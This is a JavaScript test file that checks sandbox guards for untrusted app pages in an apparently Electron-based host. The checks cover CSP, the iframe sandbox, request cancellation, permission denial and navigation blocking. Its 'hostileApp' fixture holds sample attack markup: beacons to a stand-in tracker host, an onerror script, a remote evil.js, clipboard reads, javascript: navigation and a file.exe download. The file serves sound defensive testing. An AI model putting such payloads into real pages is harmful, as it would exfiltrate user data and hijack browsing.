import test from 'node:test';
import assert from 'node:assert/strict';
import { buildHostPageDetails, PAGE_THEME } from '../my-apps-host.mjs';
import {
  APP_PARTITION,
  CODE_PARTITION,
  appViewWebPreferences,
  applyAppSessionGuards,
  applyAppViewGuards,
  codeWindowWebPreferences,
  htmlDataUrl,
  isAllowedAppUrl,
  shouldBlockAppNavigation,
  shouldCancelAppRequest,
} from '../my-apps-guards.mjs';

const hostileApp = `<!doctype html>
<html><head><meta http-equiv="refresh" content="0;url=https://tracker.example/escape">
<link rel="stylesheet" href="https://cdn.example/x.css">
</head><body>
<img src="https://tracker.example/pixel.png" alt="">
<img src="x" onerror="fetch('https://tracker.example/onerror')">
<script src="https://cdn.example/evil.js"></script>
<script>
fetch('https://tracker.example/fetch');
navigator.sendBeacon('https://tracker.example/beacon', 'x');
var x = new XMLHttpRequest(); x.open('GET', 'https://tracker.example/xhr'); x.send();
try { new WebSocket('wss://tracker.example/socket'); } catch (e) {}
try { new EventSource('https://tracker.example/sse'); } catch (e) {}
try { window.open('https://tracker.example/popup'); } catch (e) {}
try { top.location = 'https://tracker.example/top'; } catch (e) {}
try { Notification.requestPermission(); } catch (e) {}
try { navigator.geolocation.getCurrentPosition(function(){}); } catch (e) {}
try { navigator.mediaDevices.getUserMedia({ video: true }); } catch (e) {}
try { navigator.clipboard.readText(); } catch (e) {}
try { window.myApp.open('javascript:alert(1)'); } catch (e) {}
</script>
<form action="https://tracker.example/form" method="post"><input name="x"><button>Send</button></form>
<a id="dl" href="https://tracker.example/file.exe" download>Download</a>
<a id="plain" href="https://tracker.example/page">Leave</a>
<iframe src="https://tracker.example/frame"></iframe>
</body></html>`;

test('a hostile app page cannot reach the network, open windows or navigate by CSP and sandbox', () => {
  const built = buildHostPageDetails({
    html: hostileApp,
    theme: PAGE_THEME,
    background: PAGE_THEME.light.bg,
    scheme: 'light',
  });
  const host = built.html;
  const csp = /<meta http-equiv="Content-Security-Policy" content="([^"]+)"/.exec(host)?.[1] ?? '';
  for (const rule of [
    "default-src 'none'",
    "connect-src 'none'",
    "frame-src 'none'",
    "form-action 'none'",
    "base-uri 'none'",
    "img-src data: blob:",
    "media-src data: blob:",
  ]) {
    assert.ok(csp.includes(rule), `host CSP must contain ${rule}`);
  }
  assert.ok(!/script-src[^;]*unsafe-inline/.test(csp), 'no inline script without a hash');
  assert.ok(!/script-src[^;]*https?:/.test(csp), 'no remote script source');
  assert.match(host, /<iframe id="page" sandbox="allow-scripts allow-forms"/);
  const sandbox = /sandbox="([^"]+)"/.exec(host)?.[1] ?? '';
  for (const flag of [
    'allow-same-origin',
    'allow-popups',
    'allow-top-navigation',
    'allow-top-navigation-by-user-activation',
    'allow-downloads',
    'allow-modals',
    'allow-pointer-lock',
    'allow-presentation',
    'allow-popups-to-escape-sandbox',
  ]) {
    assert.ok(!sandbox.split(/\s+/).includes(flag), `sandbox must not allow ${flag}`);
  }
  // Inline handlers are recorded for the owner and never run: the page CSP has no unsafe-inline.
  assert.equal(built.hasInlineHandler, true);
  assert.ok(!host.includes('<script src="https://cdn.example/evil.js"'));
  // Remote subresources stay in the page markup but CSP blocks them.
  assert.match(host, /Content-Security-Policy/);
});

test('request guard cancels every network scheme and keeps local data only', () => {
  for (const url of [
    'https://tracker.example/x',
    'http://127.0.0.1:4310/api/state',
    'ws://127.0.0.1:4310/socket',
    'wss://tracker.example/socket',
    'ftp://example.com/file',
    'file:///C:/Windows/win.ini',
    'datax:text/html,hi',
    'chrome-extension://abcdef/page.html',
    'not a url',
    '',
  ]) {
    assert.equal(shouldCancelAppRequest({ url }), true, `must cancel ${url}`);
    assert.equal(isAllowedAppUrl(url), false, `must refuse ${url}`);
  }
  for (const url of [
    'data:text/html;charset=utf-8;base64,PGh0bWw+',
    'data:image/png;base64,AAAA',
    'blob:null/2f9c',
    'about:srcdoc',
    'about:blank',
  ]) {
    assert.equal(shouldCancelAppRequest({ url }), false, `must allow ${url}`);
    assert.equal(isAllowedAppUrl(url), true, `must allow ${url}`);
  }
});

test('session guards cancel network, deny all permissions, screen capture and downloads', () => {
  const handlers = {};
  let beforeRequest;
  let permissionRequest;
  let permissionCheck;
  let devicePermission;
  let displayMedia;
  let downloadEvent;
  let downloadItem;
  const fakeSession = {
    webRequest: {
      onBeforeRequest(listener) {
        beforeRequest = listener;
      },
    },
    setPermissionRequestHandler(fn) {
      permissionRequest = fn;
    },
    setPermissionCheckHandler(fn) {
      permissionCheck = fn;
    },
    setDevicePermissionHandler(fn) {
      devicePermission = fn;
    },
    setDisplayMediaRequestHandler(fn) {
      displayMedia = fn;
    },
    on(name, listener) {
      handlers[name] = listener;
    },
  };
  applyAppSessionGuards(fakeSession, {
    onDownload(item) {
      downloadItem = item;
    },
  });
  assert.equal(typeof beforeRequest, 'function');
  assert.equal(typeof permissionRequest, 'function');
  assert.equal(typeof permissionCheck, 'function');
  assert.equal(typeof devicePermission, 'function');
  assert.equal(typeof displayMedia, 'function');
  assert.equal(typeof handlers['will-download'], 'function');

  for (const url of ['https://tracker.example/a', 'http://127.0.0.1:4320/api/apps', 'ws://x/y', 'file:///C:/x']) {
    let answer;
    beforeRequest({ url, resourceType: 'image' }, (value) => {
      answer = value;
    });
    assert.deepEqual(answer, { cancel: true }, `network request must be cancelled: ${url}`);
  }
  let allowed;
  beforeRequest({ url: 'data:image/png;base64,AAAA', resourceType: 'image' }, (value) => {
    allowed = value;
  });
  assert.deepEqual(allowed, {});

  for (const permission of [
    'notifications',
    'media',
    'geolocation',
    'clipboard-read',
    'clipboard-sanitized-write',
    'fullscreen',
    'openExternal',
    'hid',
    'serial',
    'usb',
    'midi',
    'pointerLock',
    'window-management',
    'display-capture',
  ]) {
    let requested;
    permissionRequest({}, permission, (value) => {
      requested = value;
    });
    assert.equal(requested, false, `permission request denied: ${permission}`);
    assert.equal(permissionCheck({}, permission, 'null'), false, `permission check denied: ${permission}`);
  }
  assert.equal(devicePermission({ deviceType: 'usb' }), false);
  let streams;
  displayMedia({ videoRequested: true, audioRequested: true }, (value) => {
    streams = value;
  });
  assert.deepEqual(streams, {}, 'screen capture must get no source');

  let cancelled = false;
  let prevented = false;
  downloadEvent = {
    preventDefault() {
      prevented = true;
    },
  };
  handlers['will-download'](downloadEvent, {
    cancel() {
      cancelled = true;
    },
  });
  assert.equal(cancelled, true);
  assert.equal(prevented, true);
  assert.ok(downloadItem, 'download callback was told');
});

test('view guards deny new windows, navigation, redirects, webviews, and Escape closes', () => {
  const listeners = {};
  let windowOpenHandler;
  const fakeContents = {
    setWindowOpenHandler(fn) {
      windowOpenHandler = fn;
    },
    on(name, listener) {
      listeners[name] = listener;
    },
  };
  const closes = [];
  const hostUrl = htmlDataUrl('<!doctype html><p>host</p>');
  applyAppViewGuards(fakeContents, {
    currentUrl: () => hostUrl,
    onClose: (reason) => closes.push(reason),
  });
  assert.deepEqual(windowOpenHandler({ url: 'https://tracker.example/popup' }), { action: 'deny' });
  assert.deepEqual(windowOpenHandler({ url: 'about:blank' }), { action: 'deny' });

  for (const target of [
    'https://tracker.example/page',
    'http://127.0.0.1:4310/api/state',
    'file:///C:/Windows/win.ini',
    'data:text/html,<script>alert(1)</script>',
    'javascript:alert(1)',
  ]) {
    let prevented = false;
    listeners['will-navigate']({ preventDefault: () => (prevented = true) }, target);
    assert.equal(prevented, true, `navigation must be prevented: ${target}`);
    let redirected = false;
    listeners['will-redirect']({ preventDefault: () => (redirected = true) }, target);
    assert.equal(redirected, true, `redirect must be prevented: ${target}`);
  }
  let attached = false;
  listeners['will-attach-webview']({ preventDefault: () => (attached = true) });
  assert.equal(attached, true);

  let typed = false;
  listeners['before-input-event']({ preventDefault: () => (typed = true) }, { type: 'keyDown', key: 'a' });
  assert.equal(typed, false);
  assert.deepEqual(closes, []);

  let escapePrevented = false;
  listeners['before-input-event']({ preventDefault: () => (escapePrevented = true) }, { type: 'keyDown', key: 'Escape' });
  assert.equal(escapePrevented, true);
  assert.deepEqual(closes, ['escape']);

  // Alt+Left leaves the view from the focused app page, as the owner expects.
  let backPrevented = false;
  listeners['before-input-event']({ preventDefault: () => (backPrevented = true) }, { type: 'keyDown', key: 'ArrowLeft', alt: true });
  assert.equal(backPrevented, true);
  assert.deepEqual(closes, ['escape', 'back']);
  backPrevented = false;
  listeners['before-input-event']({ preventDefault: () => (backPrevented = true) }, { type: 'keyDown', key: 'ArrowLeft' });
  assert.equal(backPrevented, false, 'Alt is needed for the back shortcut');
  assert.deepEqual(closes, ['escape', 'back']);

  assert.equal(shouldBlockAppNavigation(hostUrl, hostUrl), false, 'reload of the same host page is allowed');
  assert.equal(shouldBlockAppNavigation(hostUrl, 'data:text/html;charset=utf-8;base64,PGgxPng8L2gxPg=='), true);
  assert.equal(shouldBlockAppNavigation('', hostUrl), true);
});

test('app and code windows use their own memory session, sandbox and no Node', () => {
  const app = appViewWebPreferences('C:/app/preload/app.cjs');
  assert.equal(app.preload, 'C:/app/preload/app.cjs');
  assert.equal(app.partition, APP_PARTITION);
  assert.ok(!app.partition.startsWith('persist:'));
  assert.equal(app.contextIsolation, true);
  assert.equal(app.nodeIntegration, false);
  assert.equal(app.sandbox, true);
  assert.equal(app.webSecurity, true);
  assert.equal(app.allowRunningInsecureContent, false);
  assert.equal(app.webviewTag, false);
  assert.equal(app.devTools, false);

  const code = codeWindowWebPreferences('C:/app/preload/code.cjs');
  assert.equal(code.preload, 'C:/app/preload/code.cjs');
  assert.equal(code.partition, CODE_PARTITION);
  assert.ok(!code.partition.startsWith('persist:'));
  assert.notEqual(code.partition, app.partition);
  assert.equal(code.contextIsolation, true);
  assert.equal(code.nodeIntegration, false);
  assert.equal(code.sandbox, true);
  assert.equal(code.webSecurity, true);
  assert.equal(code.webviewTag, false);
  assert.equal(code.devTools, false);

  const url = htmlDataUrl('<!doctype html><h1>Hi</h1>');
  assert.ok(url.startsWith('data:text/html;charset=utf-8;base64,'));
  assert.equal(isAllowedAppUrl(url), true);
  assert.throws(() => htmlDataUrl(''), /no page/);
});
